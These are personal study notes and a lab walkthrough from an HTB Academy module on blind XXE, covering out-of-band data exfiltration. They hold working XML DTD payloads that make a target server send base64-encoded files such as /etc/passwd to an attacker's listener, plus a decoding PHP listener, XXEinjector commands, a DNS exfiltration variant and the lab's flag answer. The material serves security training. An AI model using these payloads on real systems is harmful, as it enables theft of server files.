# Blind Data Exfiltration (XXE)

> **Module:** Web Attacks (HTB Academy, CPTS path)
> **Section:** Blind Data Exfiltration
> **Status:** Read ✅ | Labs / practice: ⬜

---

## 1. Overview

- Previous section's blind case still had an escape hatch: **PHP errors were displayed**, which leaked file content.
- This section: **fully blind XXE** — no entity output **and** no errors shown.
- Solution: **Out-of-Band (OOB) Data Exfiltration** — same family of technique as blind SQLi, blind command injection, blind XSS (see those modules for parallels).

---

## 2. Out-of-Band (OOB) Data Exfiltration

### 2.1 Core Idea
- Earlier attacks were *already* "out-of-band" in one sense — hosting a DTD file and making the target fetch it.
- **This time:** instead of the app reflecting the file content back to us, we make the **target server send the file content TO us**, via an outbound HTTP request.

### 2.2 Building the Payload

**Step 1 — Base64-encode the target file (reuse the PHP filter trick):**

```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % oob "<!ENTITY content SYSTEM 'http://OUR_IP:8000/?content=%file;'>">
```

- `%file;` → base64 of the target file's content.
- `%oob;` → defines an entity (`content`) that makes an **outbound request to our server**, with the base64 data embedded as a **URL query parameter** (`?content=...`).
- Example: if the file contained `XXE_SAMPLE_DATA`, the target would request:
  `http://OUR_IP:8000/?content=WFhFX1NBTVBMRV9EQVRB`

### 2.3 Listener Script (auto-decode)

```php
<?php
if(isset($_GET['content'])){
    error_log("\n\n" . base64_decode($_GET['content']));
}
?>
```

**Start the listener:**

```bash
vi index.php   # paste the PHP code above
php -S 0.0.0.0:8000
```

### 2.4 Full Attack Payload

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE email [ 
  <!ENTITY % remote SYSTEM "http://OUR_IP:8000/xxe.dtd">
  %remote;
  %oob;
]>
<root>&content;</root>
```

- Structure is the **same pattern as the error-based attack** (external DTD + parameter entities), except the final entity triggers an **outbound HTTP callback** instead of an error.
- `<root>&content;</root>` is what actually **triggers** the `content` entity reference, firing the outbound request.

### 2.5 Result
- The PHP listener logs the incoming request and **auto-decodes** the base64 content, e.g.:

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
```

### 2.6 Alternative Channel — DNS OOB Exfiltration
- Instead of a URL query parameter, place the encoded data as a **subdomain**: `ENCODEDTEXT.our.website.com`.
- Capture incoming DNS traffic with a tool like **`tcpdump`**, then decode the subdomain string.
- **More advanced / more effort** than HTTP-based OOB, but useful when HTTP egress is blocked but DNS resolution isn't.

---

## 3. Automated OOB Exfiltration — XXEinjector

- Manual OOB works, but many of these techniques (basic XXE, CDATA exfil, error-based, blind OOB) can be **automated**.
- Tool: **XXEinjector**

```bash
git clone https://github.com/enjoiz/XXEinjector.git
```

### 3.1 Prepare the Request Template
- Copy the HTTP request from **Burp**, save to a file.
- Keep only the **first line of the XML body** (the declaration), then add `XXEINJECT` as a **position marker** for the tool:

```http
POST /blind/submitDetails.php HTTP/1.1
Host: 10.129.201.94
Content-Length: 169
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko)
Content-Type: text/plain;charset=UTF-8
Accept: */*
Origin: http://10.129.201.94
Referer: http://10.129.201.94/blind/
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9
Connection: close

<?xml version="1.0" encoding="UTF-8"?>
XXEINJECT
```

### 3.2 Run the Tool

```bash
ruby XXEinjector.rb --host=[tun0 IP] --httpport=8000 --file=/tmp/xxe.req --path=/etc/passwd --oob=http --phpfilter
```

| Flag | Purpose |
|---|---|
| `--host` / `--httpport` | Our IP/port to receive the OOB callback |
| `--file` | Path to the saved request template (with `XXEINJECT` marker) |
| `--path` | The file on the target to read |
| `--oob=http` | Use HTTP-based out-of-band exfiltration |
| `--phpfilter` | Base64-encode via PHP filter (same trick as manual method) |

### 3.3 Where the Output Goes
- Tool console won't print the raw data directly (because it's base64-encoded).
- Exfiltrated files are saved under the tool's **`Logs/`** directory:

```bash
cat Logs/10.129.201.94/etc/passwd.log
```

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
```

---

## 4. Key Takeaways

- **Fully blind XXE is still exploitable** — when there's no reflected output and no errors, pivot to **OOB exfiltration**: make the server talk to you instead of waiting for it to talk back in the response.
- The **OOB payload structure mirrors the error-based payload** (external DTD + parameter entities) — the only real change is the final entity's job: **trigger an outbound request** instead of **trigger a parseable error**.
- Always **base64-encode** (`php://filter/convert.base64-encode`) before embedding file content in a URL — raw content with special characters would break the URL/request.
- **DNS exfiltration** is the fallback for cases where **outbound HTTP is blocked** but DNS resolution still works — a useful detail for restrictive network environments.
- **XXEinjector** automates the entire family of techniques from this module (basic, CDATA, error-based, OOB) — worth learning as a time-saver once the manual methods are understood.

---

## 5. Decision Guide — Full Picture (All XXE File-Read Methods)

| Situation | Method |
|---|---|
| Output reflected, file is XML-safe | Basic XXE (`file://`) |
| Output reflected, file unsafe for XML, PHP backend | `php://filter/convert.base64-encode` |
| Output reflected, file unsafe for XML, any backend | CDATA + parameter entities |
| No reflection, but errors shown | Error-based XXE |
| No reflection, no errors (fully blind) | **OOB exfiltration (HTTP or DNS)** |
| Any of the above, but want automation | **XXEinjector** |

---

## 6. Methodology Checklist (reusable)

1. Confirm there's truly **no reflected output and no visible errors** before going the OOB route (cheaper methods first).
2. Set up a **listener** (simple PHP server, or `tcpdump` for DNS) on your attacking machine.
3. Build the OOB DTD: `%file` (base64 via PHP filter) + `%oob` entity pointing to your server with `%file;` embedded in the URL.
4. Trigger it from the target via an external DTD reference + `<root>&content;</root>` (or equivalent).
5. Decode the received base64 data.
6. For repeated/multiple extractions, switch to **XXEinjector** with the appropriate flags (`--oob=http`, `--phpfilter`, `--path`).
7. Check the tool's `Logs/` directory for exfiltrated content when using XXEinjector.

---

## 7. Things to Revisit / Work On

- [ ] Practice the manual OOB chain end-to-end on the `/blind` HTB exercise (listener script + payload)
- [ ] Set up and run **XXEinjector** against the same exercise, compare results to the manual method
- [ ] Try DNS-based OOB exfiltration with `tcpdump` as a separate practice exercise
- [ ] Review the Blind SQLi / Blind Command Injection / Blind XSS modules for the broader OOB exfiltration pattern across different vuln classes
- [ ] Get comfortable reading XXEinjector's other flags/options for the non-OOB techniques (basic, CDATA, error-based)
- [ ] Next section: likely XXE Prevention (wrapping up the XXE sub-topic and the full Web Attacks module)
- [ ] Skills assessment for XXE

---

## 8. My Notes

<!-- Add your own listener setups, payloads, and lab findings below -->

Question 1
Using Blind Data Exfiltration on the '/blind' page to read the content of '/327a6c4304ad5938eaf0efb6cc3e53dc.php' and get the flag.

### Firstly i capture the request with burpsuite and send to repeater
"POST /blind/submitDetails.php"

> git clone https://github.com/enjoiz/XXEinjector.git
> cd XXEinjector/

### i copied and post the request to the "/tmp/xxe.req"
>  nano /tmp/xxe.req
content :

POST /blind/submitDetails.php HTTP/1.1
Host: 10.129.72.219
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: text/plain;charset=UTF-8
Content-Length: 163
Origin: http://10.129.72.219
Connection: keep-alive
Referer: http://10.129.72.219/blind/
Priority: u=0

<?xml version="1.0" encoding="UTF-8"?>
XXEINJECT

> ruby XXEinjector.rb --host=10.10.17.43 --httpport=8000 --file=/tmp/xxe.req --path=/327a6c4304ad5938eaf0efb6cc3e53dc.php --oob=http --phpfilter

> cd Logs/
> cd 10.129.72.219/
> cat 327a6c4304ad5938eaf0efb6cc3e53dc.php.log 
<?php $flag = "HTB{1_d0n7_n33d_0u7pu7_70_3xf1l7r473_d474}"; ?>

### OR

### Firstly i capture the request with burpsuite and send to repeater
>nano xxe.dtd
content :
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/327a6c4304ad5938eaf0efb6cc3e53dc.php">
<!ENTITY % oob "<!ENTITY content SYSTEM 'http://10.10.17.43:8000/?content=%file;'>">

> nano index.php
content :
<?php
if(isset($_GET['content'])){
    error_log("\n\n" . base64_decode($_GET['content']));
}
?>

### i started a php listener
> php -S 0.0.0.0:8000

### At the burpsuite repeater, i modify the request and send it
POST /blind/submitDetails.php HTTP/1.1
Host: 10.129.72.219
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: text/plain;charset=UTF-8
Content-Length: 169
Origin: http://10.129.72.219
Connection: keep-alive
Referer: http://10.129.72.219/blind/
Priority: u=0

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE email [ 
  <!ENTITY % remote SYSTEM "http://10.10.17.43:8000/xxe.dtd">
  %remote;
  %oob;
]>
<root>&content;</root>

### Back to the listener 

[Wed Nov 25 15:58:25 2026] 10.129.72.219:43348 [200]: GET /?content=PD9waHAgJGZsYWcgPSAiSFRCezFfZDBuN19uMzNkXzB1N3B1N183MF8zeGYxbDdyNDczX2Q0NzR9IjsgPz4K
[Wed Nov 25 15:58:25 2026] 10.129.72.219:43348 Closing
[Wed Nov 25 15:58:26 2026] 10.129.72.219:43350 Accepted
[Wed Nov 25 15:58:26 2026] 

<?php $flag = "HTB{1_d0n7_n33d_0u7pu7_70_3xf1l7r473_d474}"; ?>



Answer : HTB{1_d0n7_n33d_0u7pu7_70_3xf1l7r473_d474}
